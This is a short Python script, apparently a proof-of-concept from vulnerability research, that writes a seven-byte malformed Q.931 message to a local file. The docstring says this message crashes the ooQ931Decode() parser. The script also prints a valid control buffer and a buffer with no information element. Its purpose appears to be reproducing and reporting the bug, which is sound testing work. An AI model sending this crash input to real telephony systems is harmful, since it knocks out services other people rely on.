#!/usr/bin/env python3
"""R37: emit the minimal raw Q.931 buffer that crashes ooQ931Decode().

This script only writes a local file. It does not contact any host.
"""
from pathlib import Path

TRIGGER = bytes.fromhex("08 02 00 00 05 28 01")
BASELINE_VALID = bytes.fromhex("08 02 00 00 05 28 01 41")
BASELINE_NO_IE = bytes.fromhex("08 02 00 00 05")

if __name__ == "__main__":
    out = Path(__file__).with_name("trigger_len01.bin")
    out.write_bytes(TRIGGER)
    print(f"wrote {out} ({len(TRIGGER)} bytes): {TRIGGER.hex(' ')}")
    print(f"valid control: {BASELINE_VALID.hex(' ')}")
    print(f"no-IE control: {BASELINE_NO_IE.hex(' ')}")
